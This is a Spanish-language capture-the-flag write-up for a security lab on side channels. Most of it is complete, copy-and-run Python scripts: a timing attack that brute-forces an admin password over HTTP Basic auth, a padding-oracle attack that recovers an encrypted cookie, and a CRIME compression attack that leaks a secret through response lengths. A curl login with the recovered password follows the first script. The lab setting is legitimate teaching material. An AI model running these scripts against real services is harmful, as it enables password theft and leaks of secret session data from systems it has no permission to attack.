# C3 - Side Channels

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

## 1. Power Attack

No necesita script: se leen los bits del diagrama SVG a mano y se agrupan de 8 en 8.
Resultado: `seclab{power attack}`

---

## 2. Timing Attack

Objetivo: Explotar diferencias de tiempo en la validación de contraseñas.

> **Qué lo hacía lento/colgado**: `requests.get()` sin sesión abre una conexión TCP **nueva**
> en cada request. El server del lab es single-thread y se satura de conexiones → se cuelga en
> `sock.connect()`. La clave es una `requests.Session()` con keep-alive: reusa **una sola**
> conexión TCP para los miles de requests. Eso lo acelera ~10x y de paso elimina los cuelgues.
>
> Además: el minimo de pocas muestras (el ruido de red solo suma atraso, nunca resta) y un
> `timeout` para descartar cualquier request puntual que no responda sin frenar todo. La señal
> es clarísima (el carácter correcto tarda ~5x más), así que con 5 muestras alcanza y sobra.

### Crear el script

```bash
cat > /tmp/timing.py << 'EOF'
import requests
import string

URL = "http://10.168.192.7:7138"
REPEATS = 5                 # muestras por caracter (la señal es ~5x, con pocas basta)
TIMEOUT = (3, 5)            # (connect, read) segundos
CHARS = string.ascii_lowercase + string.ascii_uppercase + string.digits

session = requests.Session()  # keep-alive: reusa UNA conexion TCP para todo (10x mas rapido)

def best_time(password: str):
    best = None
    for _ in range(REPEATS):
        try:
            r = session.get(URL, auth=("admin", password), timeout=TIMEOUT)
        except requests.exceptions.RequestException:
            continue  # request puntual fallida: la descartamos y seguimos
        if r.status_code != 401:
            return None, r  # contraseña encontrada
        t = r.elapsed.total_seconds()
        if best is None or t < best:
            best = t
    return best, None

def main():
    password = ""
    while len(password) < 12:
        scores = []
        for c in CHARS:
            t, r = best_time(password + c)
            if r is not None:
                print(password + c)
                return
            if t is not None:
                scores.append((t, c))

        if not scores:
            continue  # toda la posicion fallo: reintentar sin avanzar

        scores.sort(reverse=True)
        password += scores[0][1]
        top = ", ".join(f"{c!r}:{t*1000:.1f}ms" for t, c in scores[:3])
        print(f"[{len(password):02d}/12] password={password}  top=[{top}]")

    print(password)

if __name__ == "__main__":
    main()
EOF
```

### Correrlo

Con keep-alive son ~5 x 62 x 12 ≈ 3700 requests sobre una sola conexión, debería tardar
menos de un minuto. El "top" de cada paso muestra el ganador vs los siguientes para confirmar
que la señal es clara:

```bash
python3 /tmp/timing.py
```

### Verificar la contraseña encontrada

Reemplazá `PASSWORD` por lo que imprimió `timing.py` (no es un valor fijo, lo calcula el script):

```bash
curl -u admin:PASSWORD http://10.168.192.7:7138
```

---

## 3. Padding Oracle Attack

### Crear el script

```bash
cat > /tmp/padding_oracle.py << 'EOF'
import binascii
import requests

BASE: str = "http://10.168.192.7:7195"

def get_q() -> tuple[bytes, bytearray]:
    r: requests.Response = requests.get(f"{BASE}/encrypt")
    r.raise_for_status()
    b: bytes = binascii.unhexlify(r.text.strip())
    nonce: bytes = b[:12]
    c_bytes: bytearray = bytearray(b[12:])
    return nonce, c_bytes

def get_oracle(nonce: bytes, c_bytes: bytearray) -> int:
    r: requests.Response = requests.get(f"{BASE}/verify", params={"q": (nonce + c_bytes).hex()})
    return r.status_code

def recover_cookie() -> bytes:
    nonce, c = get_q()
    rec: list[int] = [0] * 15
    t_prev: int = 0x01

    for k in range(1, 16):
        t: int = k + 1
        base: bytearray = bytearray(c)
        delta_all: int = t_prev ^ t
        for j in range(k):
            base[-1 - j] ^= delta_all
        idx: int = -1 - k
        for g in range(256):
            trial: bytearray = bytearray(base)
            trial[idx] ^= g ^ t
            s = get_oracle(nonce, trial)
            if s in (403, 200):
                rec[-k] = g
                c = trial
                t_prev = t
                break
        val: int = rec[-k]
        print(f"[{k:02d}/15] {chr(val)} (0x{val:02x})")
    return bytes(rec)

def get_flag(cookie: str) -> None:
    r: requests.Response = requests.get(f"{BASE}/flag", params={"q": cookie}, timeout=(3, 10))
    print("\n/flag ->", r.status_code, "->", r.text.strip())

def main() -> None:
    cookie: str = recover_cookie().decode("utf-8")
    print("-------------------------------")
    print("Cookie:", cookie)
    get_flag(cookie)

if __name__ == "__main__":
    main()
EOF
```

### Correrlo

```bash
python3 /tmp/padding_oracle.py
```

---

## 4. CRIME Attack

### Crear el script

```bash
cat > /tmp/crime.py << 'EOF'
import requests, string

URL = "http://10.168.192.7:7422"
ALPH = string.ascii_letters + string.digits + " -<>{}"
K = 8

def L(q):
    return int(requests.get(URL, params={"q": q}).headers["Content-Length"])

known = "seclab{"

while len(known) < 23:
    base = L(known * K)
    best = min((L((known + c) * K) - base, c) for c in ALPH if c not in known)[1]
    known += best
    print(known)
EOF
```

### Correrlo

```bash
python3 /tmp/crime.py
```
